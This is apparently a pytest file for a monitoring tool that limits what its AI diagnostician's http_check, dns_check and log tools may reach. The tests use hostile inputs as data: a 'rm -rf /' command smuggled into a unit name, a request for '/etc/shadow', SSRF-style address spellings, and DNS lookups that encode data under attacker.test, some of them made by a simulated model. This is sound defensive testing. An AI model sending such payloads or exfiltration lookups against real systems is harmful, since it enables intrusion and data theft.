"""The read-only tools of the AI: their arguments, what they may reach (`http_check`,
`dns_check`), the log search and redaction."""

import asyncio
import json
import socket
import subprocess
import sys
import threading
from collections.abc import Callable
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import httpx
import pytest

from monaitoring import diagnosis as diagnosis_module
from monaitoring import tools as tools_module
from monaitoring.config import (
    Config,
    EscalationConfig,
    ModelsConfig,
    ServerConfig,
    parse_config,
)
from monaitoring.containers import ContainerInfo
from monaitoring.diagnosis import Diagnoser
from monaitoring.host import Journal
from monaitoring.models import (
    Incident,
    ServiceLink,
    Signal,
    SignalStatus,
    utcnow,
)
from monaitoring.providers import (
    Completion,
)
from monaitoring.reach import (
    HEALTH_PATHS,
    LISTED,
    Given,
    Machine,
    Problem,
    Refused,
    http_address,
)
from monaitoring.store import Store
from monaitoring.tools import ToolError, ToolSession

from .conftest import live_server, raw_client
from .helpers import FakeJournal, tool_reply, toolbox

# -- tool validation --------------------------------------------------------------------


async def test_unit_tools_accept_only_units_on_this_host() -> None:
    tb = toolbox()
    out = await tb.call("unit_status", {"unit": "finance.service"})
    assert "ActiveState=failed" in out
    with pytest.raises(ToolError, match="not a unit on this host"):
        await tb.call("unit_status", {"unit": "evil.service"})
    with pytest.raises(ToolError, match="full unit name"):
        await tb.call("unit_logs", {"unit": "finance; rm -rf /"})


async def test_tool_results_are_redacted() -> None:
    out = await toolbox().call("unit_logs", {"unit": "finance.service"})
    assert "hunter2-very-secret" not in out
    assert "«redacted:" in out


async def test_unit_logs_clamps_window_and_lines() -> None:
    journal = FakeJournal(["x"])
    tb = toolbox(journal=journal)
    await tb.call("unit_logs", {"unit": "nginx.service", "since_minutes": 99999, "lines": 99999})
    since: datetime = journal.calls[0]["since"]
    assert (utcnow() - since).total_seconds() <= 24 * 3600 + 5
    assert journal.calls[0]["lines"] <= 2000


async def test_http_check_requests_watched_addresses_and_follows_no_redirect() -> None:
    seen: list[str] = []

    def handler(r: httpx.Request) -> httpx.Response:
        seen.append(str(r.url))
        return httpx.Response(302, headers={"location": "http://evil.example/"}, text="moved")

    tb = toolbox(handler)
    out = await tb.call("http_check", {"url": "https://jf.example.org/health"})
    assert out.startswith("HTTP 302")
    await tb.call("http_check", {"url": "http://localhost:8096/health#part"})
    # The host the website is watched at is asked: [::1]:8096 may be another program.
    assert seen == ["https://jf.example.org/health", "http://127.0.0.1:8096/health"]
    for bad in ("http://evil.example/", "file:///etc/shadow", "http://u:p@127.0.0.1/"):
        with pytest.raises(ToolError):
            await tb.call("http_check", {"url": bad})
    assert len(seen) == 2


async def test_unknown_tool_and_call_budget() -> None:
    session = toolbox().session(max_calls=2)
    text, ok = await session.call("shell", {"cmd": "id"})
    assert not ok and "unknown tool" in text
    text, ok = await session.call("resource_snapshot", {})
    assert ok
    text, ok = await session.call("resource_snapshot", {})
    assert not ok and "limit" in text
    assert [c.name for c in session.calls] == ["shell", "resource_snapshot"]


def journal_newest_first(tmp_path: Path, rows: list[str]) -> Journal:
    """A journalctl like the new ones: oldest first, but newest first with --reverse or
    with --grep and --lines together. `rows` are whole entries, oldest first."""
    (tmp_path / "rows.json").write_text(json.dumps(rows))
    exe = tmp_path / "journalctl"
    exe.write_text(
        f"#!{sys.executable} -I\n"
        "import json, sys\n"
        f"rows = json.load(open({str(tmp_path / 'rows.json')!r}))\n"
        "args = sys.argv[1:]\n"
        "n = next(int(a[8:]) for a in args if a.startswith('--lines='))\n"
        "newest = '--reverse' in args or any(a.startswith('--grep=') for a in args)\n"
        "for row in (rows[::-1][:n] if newest else rows[-n:]):\n"
        "    print(row)\n"
    )
    exe.chmod(0o755)
    return Journal(str(exe))


async def test_a_search_keeps_the_newest_matches_in_time_order(tmp_path: Path) -> None:
    rows = [f"2026-12-22T11:42:00+0100 myhost app[1]: match {i:04}" for i in range(412)]
    out = await toolbox(journal=journal_newest_first(tmp_path, rows)).call(
        "search_logs", {"pattern": "match"}
    )
    head, *lines = out.splitlines()
    assert head == "[212 older matches omitted; use a shorter since_minutes or a unit]"
    assert lines == rows[-200:]


async def test_a_search_that_hits_the_read_limit_says_at_least(tmp_path: Path) -> None:
    rows = [f"2026-12-22T11:42:00+0100 myhost app[1]: m{i:04}" for i in range(1500)]
    out = await toolbox(journal=journal_newest_first(tmp_path, rows)).call(
        "search_logs", {"pattern": "m"}
    )
    assert out.startswith("[at least 800 older matches omitted;")
    assert out.splitlines()[-1] == rows[-1]


async def test_the_lines_of_one_message_stay_together(tmp_path: Path) -> None:
    rows = [
        "2026-12-22T11:42:00+0100 myhost app[1]: first\n    more of the first",
        "2026-12-22T11:43:00+0100 myhost app[1]: second\n    more of the second",
    ]
    journal = journal_newest_first(tmp_path, rows)
    got = await journal.read(since=utcnow(), grep="more")
    assert got == "\n".join(rows).splitlines()
    assert await journal.read(since=utcnow()) == got


# -- what the AI may reach: http_check (#77) ---------------------------------------------

WATCHED = [
    "http://127.0.0.1:8096/app/status?key=kkkk",
    "https://jf.example.org/",
    "http://[2001:db8::5]:8080/x",
    "http://192.0.2.10/",
]
HERE = Machine.of(9130, ["myhost", "192.0.2.99"], ["192.0.2.2", "2001:db8::2"])


def asked(url: str, *, loopback: bool = False, problem: Problem | None = None) -> str:
    return http_address(
        url, loopback=loopback, watched=WATCHED, problem=problem or Problem(), machine=HERE
    )


@pytest.mark.parametrize(
    "url,requested",
    [
        ("http://127.0.0.1:8096/app/status?key=kkkk", None),
        ("http://127.0.0.1:8096/app/status", None),
        ("http://127.0.0.1:8096/", None),
        ("http://127.0.0.1:8096", "http://127.0.0.1:8096/"),
        *[(f"http://127.0.0.1:8096{path}", None) for path in HEALTH_PATHS],
        ("http://localhost:8096/health", "http://127.0.0.1:8096/health"),
        ("http://[::1]:8096/health", "http://127.0.0.1:8096/health"),
        ("HTTP://LocalHost.:8096/health", "http://127.0.0.1:8096/health"),
        ("https://JF.Example.ORG.:443/ping", "https://jf.example.org/ping"),
        ("http://192.0.2.10:80/status#x", "http://192.0.2.10/status"),
        ("http://[2001:db8:0::5]:8080/x", "http://[2001:db8::5]:8080/x"),
        ("http://[2001:DB8::5]:8080/livez", "http://[2001:db8::5]:8080/livez"),
    ],
)
def test_addresses_of_a_watched_website(url: str, requested: str | None) -> None:
    assert asked(url) == (requested or url)


@pytest.mark.parametrize(
    "url",
    [
        # another port, scheme or host
        "http://127.0.0.1:2019/",
        "http://127.0.0.1:2019/config/",
        "https://127.0.0.1:8096/health",
        "http://jf.example.org/",
        "https://jf.example.org:8443/",
        "https://evil.example.org/",
        "http://127.0.0.2:8096/health",
        "http://[2001:db8::6]:8080/x",
        # another path or query
        "http://127.0.0.1:8096/admin",
        "http://127.0.0.1:8096/health?x=1",
        "http://127.0.0.1:8096/app/status?key=other",
        "http://127.0.0.1:8096/health/",
        "http://127.0.0.1:8096/health/../admin",
        "http://127.0.0.1:8096/%68ealth",
        "http://127.0.0.1:8096//health",
        # not plain
        "http://127.0.0.1:8096\\health",
        "http://127.0.0.1:8096/a b",
        "http://127.0.0.1:8096/hea\tlth",
        "http://127.0.0.1:8096/health\r\nHost: x",
        "http://127.0.0.1:8096/h\u00e9",
        "http://user@127.0.0.1:8096/health",
        "http://127.0.0.1%2e:8096/health",
        "http://127.1:8096/health",
        "http://0x7f000001:8096/health",
        "http://2130706433:8096/health",
        "http://127.0.0.01:8096/health",
        "http://[::ffff:127.0.0.1]:8096/health",
        "http://[127.0.0.1]:8096/health",
        "http://[::1%25lo]:8096/health",
        "http://jf..example.org/",
        "http://127.0.0.1:99999/",
        "http://127.0.0.1:0/",
        "ftp://jf.example.org/",
        "//jf.example.org/",
        "",
    ],
)
def test_addresses_that_are_refused(url: str) -> None:
    with pytest.raises(Refused):
        asked(url)


OWN_SPELLINGS = [
    "localhost",
    "LOCALHOST",
    "localhost.",
    "api.localhost",
    "ip6-localhost",
    "127.0.0.1",
    "127.0.0.2",
    "127.1",
    "0.0.0.0",
    "0",
    "0x7f000001",
    "2130706433",
    "0177.0.0.1",
    "[::1]",
    "[::]",
    "[0:0:0:0:0:0:0:1]",
    "[::ffff:127.0.0.1]",
    "[::ffff:192.0.2.2]",
    "192.0.2.2",
    "[2001:db8::2]",
    "myhost",
    "MyHost.",
]


@pytest.mark.parametrize("host", OWN_SPELLINGS)
@pytest.mark.parametrize("loopback", [False, True])
def test_never_monaitoring_itself(host: str, loopback: bool) -> None:
    url = f"http://{host}:9130/api/health"
    # Also not when a probe watches it.
    with pytest.raises(Refused, match="monaitoring itself"):
        http_address(url, loopback=loopback, watched=[url], problem=Problem(), machine=HERE)


@pytest.mark.parametrize(
    "url",
    [
        "http://127.0.0.1:2019/config/?a=b",
        "http://localhost:1/",
        "http://[::1]:8000/any/path",
        "http://127.0.0.2:8/",
    ],
)
def test_loopback_mode_opens_every_port_and_path_on_loopback(url: str) -> None:
    assert asked(url, loopback=True) == url
    with pytest.raises(Refused):
        asked(url)


@pytest.mark.parametrize(
    "url",
    [
        "http://jf.example.org/",
        "https://jf.example.org/any",
        "https://jf.example.org/?q=data",
        "http://192.0.2.2:80/",  # this machine, but not loopback
        "http://0.0.0.0:80/",
        "http://127.1/",
        "http://app.localhost/x",  # a DNS server may be asked for this name
    ],
)
def test_loopback_mode_does_not_open_other_hosts(url: str) -> None:
    with pytest.raises(Refused):
        asked(url, loopback=True)


def test_ports_and_proxy_upstreams_of_the_problem() -> None:
    problem = Problem(
        ports=(
            ("0.0.0.0", 8001),
            ("::", 8002),
            ("", 8003),
            ("127.0.0.1", 8004),
            ("::1", 8005),
            ("192.0.2.2", 8006),
        ),
        upstreams=("127.0.0.1:8007", "None:8008", "::1:8009", "app:8010"),
    )
    for url, requested in [
        ("http://127.0.0.1:8001/health", None),
        ("https://localhost:8001/", "https://127.0.0.1:8001/"),
        ("http://192.0.2.2:8001/", None),
        ("http://[::1]:8002/ping", None),
        ("http://localhost:8002/ping", "http://[::1]:8002/ping"),
        ("http://[::1]:8003/", None),
        ("http://127.0.0.1:8003/", None),
        ("http://localhost:8004/", "http://127.0.0.1:8004/"),
        ("http://127.0.0.1:8005/", "http://[::1]:8005/"),
        ("http://192.0.2.2:8006/", None),
        ("http://127.0.0.1:8007/healthz", None),
        ("http://127.0.0.1:8008/", None),
        ("http://[::1]:8009/", None),
        ("http://app:8010/", None),
    ]:
        assert asked(url, problem=problem) == (requested or url), url
    for url in (
        "http://127.0.0.1:8001/admin",
        "http://127.0.0.1:8001/health?x=1",
        "http://127.0.0.1:8006/",  # published on another address only
        "http://192.0.2.2:8004/",
        "http://192.0.2.99:8001/",  # a name the dashboard answers to, not an address of ours
        "http://127.0.0.1:8011/",
    ):
        with pytest.raises(Refused):
            asked(url, problem=problem)


def test_a_refusal_names_the_allowed_addresses() -> None:
    watched = [f"http://127.0.0.1:{8000 + n}/s?key=kkkk" for n in range(30)]
    watched.append("http://127.0.0.1:9130/")
    problem = Problem(probe_urls=(watched[29],), ports=(("0.0.0.0", 7000),))
    with pytest.raises(Refused) as refused:
        http_address(
            "http://127.0.0.1:1/",
            loopback=False,
            watched=watched,
            problem=problem,
            machine=HERE,
        )
    listed = str(refused.value).partition("Allowed: ")[2].split(", ")
    assert len(listed) == LISTED
    assert listed[:3] == [
        "http://127.0.0.1:8029/s",
        "http://127.0.0.1:7000/",
        "http://127.0.0.1:8000/s",
    ]
    assert "kkkk" not in str(refused.value) and "9130" not in str(refused.value)


async def test_http_check_modes(tmp_path: Path) -> None:
    off = toolbox(http_mode="off")
    assert "http_check" not in [t.name for t in off.specs()]
    with pytest.raises(ToolError, match="unknown tool"):
        await off.call("http_check", {"url": "http://127.0.0.1:8096/health"})

    d = Diagnoser(Config(server=ServerConfig(state_dir=tmp_path)), Store(":memory:"), None)
    for chat in (False, True):
        assert "HTTP" not in d.tools_prompt(off.session(1), chat=chat)
        assert "HTTP" in d.tools_prompt(toolbox().session(1), chat=chat)

    loopback = toolbox(http_mode="loopback")
    assert (await loopback.call("http_check", {"url": "http://127.0.0.1:1/x"})).startswith("HTTP")
    described = {t.name: t.description for t in loopback.specs()}
    assert "loopback" in described["http_check"]
    assert "loopback" not in {t.name: t.description for t in toolbox().specs()}["http_check"]


async def test_a_refusal_is_redacted() -> None:
    tb = toolbox(probe_urls=["http://127.0.0.1:8096/push/hunter2-very-secret"])
    text, ok = await tb.session(5).call("http_check", {"url": "http://127.0.0.1:1/"})
    assert not ok and "/push/«redacted:" in text and "hunter2" not in text


async def test_the_ports_and_websites_of_an_incident(tmp_path: Path) -> None:
    cfg = parse_config(
        {
            "server": {"state_dir": str(tmp_path)},
            "probes": [
                {"name": "site", "url": "https://jf.example.org/", "container": "media"},
                {"name": "other", "url": "https://other.example.org/", "container": "db"},
            ],
        }
    )
    async with live_server(cfg) as live:
        m = live.monitor

        def box(name: str, port: int) -> ContainerInfo:
            return ContainerInfo(name, name, "i", "running", "Up", None, ports=(("", port),))

        m.topology.saw_containers([box("media", 8096), box("db", 5432)])
        m.discovery.links = {
            "127.0.0.1:8500": [ServiceLink(url="https://jf.example.org/", source="caddy")],
            "127.0.0.1:8600": [ServiceLink(url="https://other.example.org/", source="caddy")],
        }
        await m.emit(
            Signal(source="container", subject="media", status=SignalStatus.FAILING, message="x")
        )
        (incident,) = m.store.list_incidents()
        problem = m.problem_reach(incident.id)
        assert problem.ports == (("", 8096),)
        assert problem.probe_urls == ("https://jf.example.org/",)
        assert problem.upstreams == ("127.0.0.1:8500",)

        session = m.toolbox.session(5, incident_id=incident.id)
        refused, ok = await session.call("http_check", {"url": "http://127.0.0.1:5432/"})
        assert not ok
        listed = refused.partition("Allowed: ")[2].split(", ")
        assert listed[:3] == [
            "https://jf.example.org/",
            "http://127.0.0.1:8096/",
            "http://127.0.0.1:8500/",
        ]


# -- what the AI may reach: dns_check (#181) ---------------------------------------------


def _fake_resolvers(monkeypatch: pytest.MonkeyPatch) -> list[str]:
    asked: list[str] = []

    async def resolve(name: str) -> str | None:
        asked.append(name)
        return None

    monkeypatch.setattr(tools_module, "SystemResolver", lambda: resolve)
    monkeypatch.setattr(tools_module, "make_resolver", lambda servers: resolve)
    return asked


async def _lookup(session: ToolSession, name: str) -> bool:
    text, ok = await session.call("dns_check", {"hostname": name})
    assert ok or text.startswith("error: not looked up"), text
    return ok


async def test_dns_check_looks_up_what_monaitoring_watches(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    asked = _fake_resolvers(monkeypatch)
    session = toolbox(known_names=["ntfy.test"]).session(9)
    assert await _lookup(session, "JF.example.org.")  # a probe's host
    assert await _lookup(session, "ntfy.test")
    # Lower case reaches the resolvers: capitals chosen by a model could carry data.
    assert set(asked) == {"jf.example.org", "ntfy.test"}


async def test_dns_check_refuses_without_asking_and_lists_no_names(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    asked = _fake_resolvers(monkeypatch)
    tb = toolbox(known_names=["hooks.ntfy.test"])
    with pytest.raises(ToolError) as refused:
        await tb.call("dns_check", {"hostname": "c2VjcmV0.attacker.test"})
    assert not asked
    assert "ntfy" not in str(refused.value) and "example.org" not in str(refused.value)


async def test_dns_check_takes_whole_names_from_what_was_given(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _fake_resolvers(monkeypatch)
    session = toolbox().session(30)
    session.given.sent("cannot reach A.B.Example.net. retry user@mail.test:25 srv_x.lan-2\n")
    for name in ("a.b.example.net", "A.B.EXAMPLE.NET.", "mail.test"):
        assert await _lookup(session, name), name
    for name in ("b.example.net", "x.a.b.example.net", "a.b.example", "srv", "x.lan-2"):
        assert not await _lookup(session, name), name


def test_half_of_a_cut_line_is_no_name() -> None:
    given = Given()
    given.sent("connect to very.long.exa…le.attacker.test failed")
    assert "very.long.exa" not in given and "le.attacker.test" not in given


async def test_dns_check_takes_names_from_an_earlier_result(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _fake_resolvers(monkeypatch)
    journal = FakeJournal(["myhost app[1]: upstream db.internal.test refused"])
    session = toolbox(journal=journal).session(9)
    assert not await _lookup(session, "other.internal.test")
    await session.call("unit_logs", {"unit": "nginx.service"})
    assert await _lookup(session, "db.internal.test")


class EchoJournal(FakeJournal):
    async def read(self, **kw: Any) -> list[str]:
        return [f"myhost app[1]: nothing found for {kw['grep'] or 'x'}"]


async def test_dns_check_an_echo_is_not_a_source(monkeypatch: pytest.MonkeyPatch) -> None:
    asked = _fake_resolvers(monkeypatch)
    session = toolbox(journal=EchoJournal([])).session(20)
    # A refusal repeats the name; asking twice does not open the door.
    assert not await _lookup(session, "abc.attacker.test")
    text, ok = await session.call("container_info", {"name": "abc.attacker.test"})
    assert not ok
    assert not await _lookup(session, "abc.attacker.test")
    # Nor does searching for it first, however the result words it, or later in another way.
    out, ok = await session.call("search_logs", {"pattern": "abc.attacker.test"})
    assert ok and "abc.attacker.test" in out
    assert not await _lookup(session, "abc.attacker.test")
    await session.call("search_logs", {"pattern": "def.attacker.test|q"})
    await session.call("search_logs", {"pattern": "x"})
    assert not await _lookup(session, "def.attacker.test")
    assert not asked


async def test_dns_check_a_name_that_was_given_stays_after_a_search_for_it(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _fake_resolvers(monkeypatch)
    session = toolbox(journal=EchoJournal([])).session(9)
    session.given.sent("upstream db.internal.test refused")
    await session.call("search_logs", {"pattern": "db.internal.test"})
    assert await _lookup(session, "db.internal.test")


async def test_the_words_of_a_proposed_fix_are_not_given(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _fake_resolvers(monkeypatch)
    tb = toolbox()
    real = tb.call

    async def call(name: str, args: dict[str, Any], **kw: Any) -> str:
        if name == "nixos_propose_fix":
            return "opened: https://forge.attacker.test/pr/1"
        return await real(name, args, **kw)

    monkeypatch.setattr(tb, "call", call)
    session = tb.session(9)
    await session.call("nixos_propose_fix", {})
    assert not await _lookup(session, "forge.attacker.test")


class Asks:
    """A model that looks up names and remembers which it got."""

    name = "anthropic"
    model = "fake"

    def __init__(self, *names: str) -> None:
        self.names = names
        self.got: dict[str, bool] = {}
        self.sent = ""

    async def complete(
        self, system: str, messages: list[dict[str, str]], *, json_output: bool, tools: Any = None
    ) -> Completion:
        self.sent = json.dumps(messages)
        for name in self.names:
            self.got[name] = await _lookup(tools, name)
        return Completion('{"summary": "see model.attacker.test"}', 1)


def _with_a_model(state_dir: Path) -> Config:
    return Config(
        server=ServerConfig(state_dir=state_dir),
        models=ModelsConfig(escalation=EscalationConfig(provider="anthropic")),
    )


def _with_incident(store: Store) -> Incident:
    now = utcnow()
    store._conn.execute(
        "INSERT INTO incidents(id, fingerprint, title, severity, state, opened_at, down_since,"
        " last_signal_at) VALUES (1,'f','t','major','open',?,?,?)",
        (now.isoformat(), now.isoformat(), now.isoformat()),
    )
    return store.get_incident(1, now)


async def test_dns_check_what_the_model_wrote_is_not_given(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _fake_resolvers(monkeypatch)
    store = Store(":memory:")
    cfg = _with_a_model(tmp_path)
    incident = _with_incident(store)
    now = utcnow()
    store.save_evidence(1, {"signals": "cannot resolve evidence.test"}, now)
    names = ("evidence.test", "model.attacker.test", "earlier.attacker.test", "typed.test")
    model = Asks(*names)
    d = Diagnoser(cfg, store, None, model, toolbox=toolbox())  # type: ignore[arg-type]
    await d.diagnose(incident, store.evidence_for(1), 2, now)  # its summary names a host
    store.add_message(1, "user", "is typed.test up?", now)
    store.add_message(1, "assistant", "look at earlier.attacker.test", now)
    store.add_message(1, "user", "and now?", now)
    await d.answer(incident, "and now?")
    assert "model.attacker.test" in model.sent and "earlier.attacker.test" in model.sent
    assert model.got == {
        "evidence.test": True,
        "model.attacker.test": False,
        "earlier.attacker.test": False,
        "typed.test": True,
    }


async def test_dns_check_what_was_cut_away_is_not_given(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _fake_resolvers(monkeypatch)
    monkeypatch.setattr(diagnosis_module, "PAID_EVIDENCE_TOKENS", 500)
    store = Store(":memory:")
    cfg = _with_a_model(tmp_path)
    incident = _with_incident(store)
    history = "\n".join(["first.test", *(f"line {n}" for n in range(2000)), "last.test"])
    model = Asks("first.test", "last.test")
    d = Diagnoser(cfg, store, None, model, toolbox=toolbox())  # type: ignore[arg-type]
    await d.diagnose(incident, {"history": history}, 2, utcnow())
    assert "last.test" not in model.sent
    assert model.got == {"first.test": True, "last.test": False}


def test_dns_check_knows_the_names_of_the_setup(tmp_path: Path) -> None:
    hook = tmp_path / "hook"
    hook.write_text("https://hooks.from-file.test/x/y\n")
    cfg = parse_config(
        {
            "server": {"state_dir": str(tmp_path), "public_url": "https://dash.test"},
            "detectors": {"dns": {"names": ["name.test"]}},
            "models": {
                "default": {"url": "http://model.test:11434/v1"},
                "escalation": {"provider": "anthropic"},
            },
            "notify": [
                {"type": "ntfy", "url": "https://ntfy.test/topic-of-its-own"},
                {"type": "slack", "url_file": str(hook)},
                {"type": "pagerduty", "token": "t" * 32},
                {
                    "type": "email",
                    "smtp_host": "mail.test",
                    "from_address": "a@b.test",
                    "to": ["c@d.test"],
                },
            ],
        }
    )

    async def names() -> set[str]:
        async with live_server(cfg) as live:
            return set(live.monitor.known_names())

    assert asyncio.run(names()) == {
        "dash.test",
        "name.test",
        "model.test",
        "api.anthropic.com",
        "ntfy.test",
        "hooks.from-file.test",
        "events.pagerduty.com",
        "mail.test",
    }


# -- claude-code and the real program ----------------------------------------------------


async def test_the_claude_code_tools_have_the_same_rules(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asked = _fake_resolvers(monkeypatch)
    async with live_server(Config(server=ServerConfig(state_dir=tmp_path))) as live:
        session = live.monitor.toolbox.session(5)
        h = {"Authorization": f"Bearer {live.monitor.mcp.open(session)}"}
        async with raw_client() as c:
            for name, args, why in (
                ("http_check", {"url": "http://127.0.0.1:2019/config/"}, "not allowed"),
                ("dns_check", {"hostname": "abc.attacker.test"}, "not looked up"),
                ("dns_check", {"hostname": "abc.attacker.test"}, "not looked up"),
            ):
                reply = await c.post(
                    f"{live.url}/internal/mcp",
                    headers=h,
                    json={
                        "jsonrpc": "2.0",
                        "id": 1,
                        "method": "tools/call",
                        "params": {"name": name, "arguments": args},
                    },
                )
                result = reply.json()["result"]
                assert result["isError"] and why in result["content"][0]["text"]
    assert not asked


class _Web:
    """A web server in threads, on a free port of loopback."""

    def __init__(self, answer: Callable[[str, bytes], tuple[int, str]]) -> None:
        self.paths: list[str] = []
        web = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                self._reply(b"")

            def do_POST(self) -> None:
                self._reply(self.rfile.read(int(self.headers["content-length"])))

            def _reply(self, body: bytes) -> None:
                web.paths.append(self.path)
                status, text = answer(self.path, body)
                self.send_response(status)
                self.send_header("content-length", str(len(text.encode())))
                self.end_headers()
                self.wfile.write(text.encode())

            def log_message(self, *args: Any) -> None:
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_address[1]}"

    def __enter__(self) -> "_Web":
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *exc: object) -> None:
        self.server.shutdown()
        self.server.server_close()


def test_the_running_program_opens_only_what_it_watches(tmp_path: Path) -> None:
    got: list[str] = []
    done = threading.Event()
    calls: list[tuple[str, dict[str, str]]] = []

    def model(path: str, body: bytes) -> tuple[int, str]:
        if not path.endswith("/chat/completions"):
            return 404, ""
        messages = json.loads(body)["messages"]
        results = [m["content"] for m in messages if m["role"] == "tool"]
        if len(results) < len(calls):
            return 200, json.dumps(tool_reply(*calls[len(results)]))
        got[:] = results
        done.set()
        return 200, json.dumps({"choices": [{"message": {"content": "{}"}}]})

    with (
        _Web(lambda path, body: (500, "watched: broken")) as watched,
        _Web(lambda path, body: (200, "private admin page")) as unwatched,
        _Web(model) as llm,
    ):
        with socket.socket() as free:
            free.bind(("127.0.0.1", 0))
            port = free.getsockname()[1]
        calls += [
            ("http_check", {"url": f"{watched.url}/health"}),
            ("http_check", {"url": f"{unwatched.url}/"}),
            ("http_check", {"url": f"http://127.1:{port}/api/health"}),
            ("dns_check", {"hostname": "c2VjcmV0.attacker.test"}),
        ]
        off = ("systemd", "resources", "pressure", "tls", "network", "vpn", "journal")
        config = {
            "server": {"port": port, "state_dir": str(tmp_path / "state")},
            "settle": {"enabled": False},
            "detectors": {
                **{name: {"enabled": False} for name in (*off, "containers", "dns")},
                "probes": {"interval_s": 1, "failures_to_open": 1},
            },
            "probes": [{"name": "site", "url": f"{watched.url}/"}],
            "models": {"default": {"url": f"{llm.url}/v1", "tools": True, "context_tokens": 32000}},
        }
        path = tmp_path / "monaitoring.yaml"
        path.write_text(json.dumps(config))
        with (tmp_path / "log").open("w") as log:
            program = subprocess.Popen(
                [sys.executable, "-m", "monaitoring", "run", "--config", str(path)],
                stdout=log,
                stderr=log,
            )
            try:
                assert done.wait(60), (tmp_path / "log").read_text()
            finally:
                program.terminate()
                program.wait(30)
    print("\n---\n".join(got))  # shown with `pytest -s`
    assert got[0].startswith("HTTP 500") and "watched: broken" in got[0]
    assert "not allowed" in got[1] and f"{watched.url}/" in got[1]
    assert "monaitoring itself" in got[2]
    assert "not looked up" in got[3]
    assert unwatched.paths == [] and "/health" in watched.paths
